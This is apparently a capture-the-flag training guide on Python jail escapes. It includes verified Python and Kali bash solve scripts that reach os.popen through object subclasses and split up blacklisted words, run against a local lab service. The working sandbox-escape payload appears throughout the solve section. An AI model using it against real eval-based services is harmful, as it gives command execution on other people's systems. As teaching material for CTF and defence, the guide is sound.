# Python jails (pyjail escapes)

> **Category:** Misc · Code · **Difficulty:** Intermediate → Advanced · **Owner:** all · **Lab demo:** `solves/s06_pyjail.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Programming challenges (scripted interaction)](../programming-challenges/README.md)
> **Practice first:** exercise M06 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A service evaluates your Python with restrictions (no builtins, blacklisted words, length limits). Escape to read the flag or run commands.
- **Objective:** Rebuild the capabilities the jail removed.
- **Concepts:** Object model (`__class__`, `__base__`, `__subclasses__`, `__globals__`), string building to beat blacklists.
- **Typical difficulty:** Intermediate to Advanced.

## Recognition

- `eval`/`exec` of your input; error messages like `NameError: name 'open' is not defined`.
- A list of blocked words or characters.

## Prerequisites

- `().__class__.__base__` is `object`; `object.__subclasses__()` lists every loaded class.
- Functions defined in a module carry its globals: `os._wrap_close.__init__.__globals__` is `os`'s namespace (popen, system).
- Blacklists are substring checks: build strings by concatenation (`'po'+'pen'`), `chr()` (if available), or attribute access via `getattr`.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| Python locally | Recreate the jail and test payloads offline first | `eval(payload, {'__builtins__': {}}, {})` |
| pwntools `remote` | Talk to network services | `r = remote(host, port); r.recvline(); r.sendline(b'42')` |

### Scripts and automation

- `challenges/misc/scripts/nc_solver_template.py` for sending payloads programmatically

## Solving workflow

1. Probe what's allowed: builtins? which words/characters are blocked? length limit?
2. Reproduce the jail locally.
3. Walk from a literal to `object` to a useful subclass (`_wrap_close`, `catch_warnings`, `Popen`).
4. Build blocked names by concatenation; read the flag (`popen('cat flag.txt').read()`) or open it.

**If that fails:**
- `__builtins__` reachable via `__globals__['__builtins__']` of any Python function.
- No dots allowed: `getattr`, `vars()`, or format-string tricks (`'{0.__class__}'.format(x)`).

## Worked example (verified in the local lab)

A 'calculator' evaluates your expression with no builtins and blocks `import, open, exec, eval, os, system, flag`.

Challenge files (`public/06/`): `README.txt`, `flag.txt`

<!-- BEGIN demo-code s06 -->
_File: `challenges/misc/scripts/lab/solves/s06_pyjail.py`_

```python
"""06 Python jail: no builtins and a word blacklist. Reach `os.popen` through object subclasses instead."""
from common import Conn, step, show, done, find_flag

step("Probe: builtins are gone, blocked words are listed")
c = Conn(61006)
c.send("open('flag.txt')"); show("open(...)", c.rest().strip())
c = Conn(61006); c.send("len('x')"); show("len('x')", c.rest().strip())
step("Every object leads to `object`, whose subclasses include os._wrap_close; its __init__ globals are os's namespace")
payload = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_c'+'lo'+'se'][0]"
           ".__init__.__globals__['po'+'pen']('cat fl'+'ag.txt').read()")
show("payload", payload)
show("blocked words in payload", [w for w in ["import", "open", "exec", "eval", "os", "system", "flag"] if w in payload.lower()])
c = Conn(61006)
c.send(payload)
out = c.rest()
show("server", out.strip())
done(find_flag(out))
```
<!-- END demo-code s06 -->

Output of the verified run:

<!-- BEGIN demo-output s06 -->
```text
$ python3 solves/s06_pyjail.py
[*] Probe: builtins are gone, blocked words are listed
    open(...): calc> Blocked: ['open', 'flag']
    len('x'): calc> NameError: name 'len' is not defined
[*] Every object leads to `object`, whose subclasses include os._wrap_close; its __init__ globals are os's namespace
    payload: [c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_c'+'lo'+'se'][0].__init__.__globals__['po'+'pen']('cat fl'+'ag.txt').read()
    blocked words in payload: []
    server: calc> FLAG{subclasses_open_every_door}
[+] FLAG: FLAG{subclasses_open_every_door}
```
<!-- END demo-output s06 -->

**Why it works:** the payload never contains a blocked substring: `_wrap_close` and `popen` are assembled from pieces, and the path through `object.__subclasses__()` needs no builtins.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s06 -->
_File: `challenges/misc/scripts/lab/solves/s06_pyjail.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 06 Python jail from a Kali terminal: probe with ncat, then send the subclasses payload (blocked words split up).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
echo "open('flag.txt')" | ncat 127.0.0.1 61006; echo
echo "len('x')" | ncat 127.0.0.1 61006; echo
payload="[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_c'+'lo'+'se'][0].__init__.__globals__['po'+'pen']('cat fl'+'ag.txt').read()"
echo "$payload" | ncat 127.0.0.1 61006 | tee /tmp/m06; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/m06 | head -1)"
```
<!-- END demo-kali s06 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s06 -->
```text
$ bash solves/s06_pyjail.sh
calc> Blocked: ['open', 'flag']

calc> NameError: name 'len' is not defined

calc> FLAG{subclasses_open_every_door}


[+] FLAG: FLAG{subclasses_open_every_door}
```
<!-- END demo-kali-output s06 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Payload contains a blocked substring by accident (`_wrap_close` contains `os`: our first attempt was blocked).
- Index of a subclass differs between Python versions: search by name instead of a fixed index.

### Advanced techniques and variations

- Audit hooks, `sys.addaudithook` jails; bytecode-level jails; Unicode normalisation tricks (`ｅval` → `eval` via NFKC in identifiers).

## Quick reference

| Clue / situation | First action |
|---|---|
| No builtins | `().__class__.__base__.__subclasses__()` |
| Word blacklist | Concatenate strings |
